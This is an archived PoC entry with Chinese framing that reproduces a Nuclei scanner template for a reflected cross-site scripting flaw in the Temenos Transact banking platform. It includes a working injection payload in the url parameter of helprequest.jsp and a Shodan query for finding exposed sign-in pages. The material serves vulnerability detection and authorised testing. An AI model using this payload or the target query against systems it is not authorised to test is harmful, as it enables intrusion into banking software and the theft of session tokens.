---
title: 'temenos-transact-xss: Temenos Transact - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Temenos Transact
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/temenos-transact-xss.yaml
biupoc_url: https://poc.biu.life/ti/75VX37OI0a21arpH3ZHIK4gLJAtdxSLA44pHBW4qfkitR2nvPWnhixlNXQ4QE1U_FZNT8Un8ttJpdCwKiFQzMmQYnHKPWHUD7qar
references: []
---

# temenos-transact-xss: Temenos Transact - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/75VX37OI0a21arpH3ZHIK4gLJAtdxSLA44pHBW4qfkitR2nvPWnhixlNXQ4QE1U_FZNT8Un8ttJpdCwKiFQzMmQYnHKPWHUD7qar) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Temenos Transact
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

Multiple vulnerabilities in Temenos Transact (formerly T24) that allows multiple reflected cross-site scripting (XSS) attacks.

## PoC

```yaml
id: temenos-transact-xss

info:
  name: Temenos Transact - Cross-Site Scripting
  author: qotoz
  severity: high
  description: |
    Multiple vulnerabilities in Temenos Transact (formerly T24) that allows multiple reflected cross-site scripting (XSS) attacks.
  impact: |
    Attackers can inject malicious JavaScript through the helprequest.jsp component, potentially stealing banking credentials and session tokens from employees using the Temenos core banking platform.
  remediation: |
    Update Temenos Transact to a patched version that properly sanitizes the url parameter in helprequest.jsp and encodes output to prevent XSS attacks.
  reference:
    - https://www.qotoz.com/posts/Temenos-Transact-XSS-CVE/
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"transact sign in","t24 sign in"
  tags: temenos,transact,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jsps/helprequest.jsp?url=%27)%22+onerror=%22confirm(%27document.domain%27)%22"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - setupHelp('')" onerror="confirm('document.domain')

      - type: word
        part: content_type
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502206c75221dbe40fa444190973dc2aea7ddb7ba7c0ec264d3fb509f01b7dd1d79cc022100899eec1e35688e98218be3145ea02a6298f6f0961d420177cadcb17935195d8e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_temenos-transact-xss-temenos-transact-cross-site-scripting.yaml`](../../pocs/2026/2026_temenos-transact-xss-temenos-transact-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/temenos-transact-xss.yaml
- 无
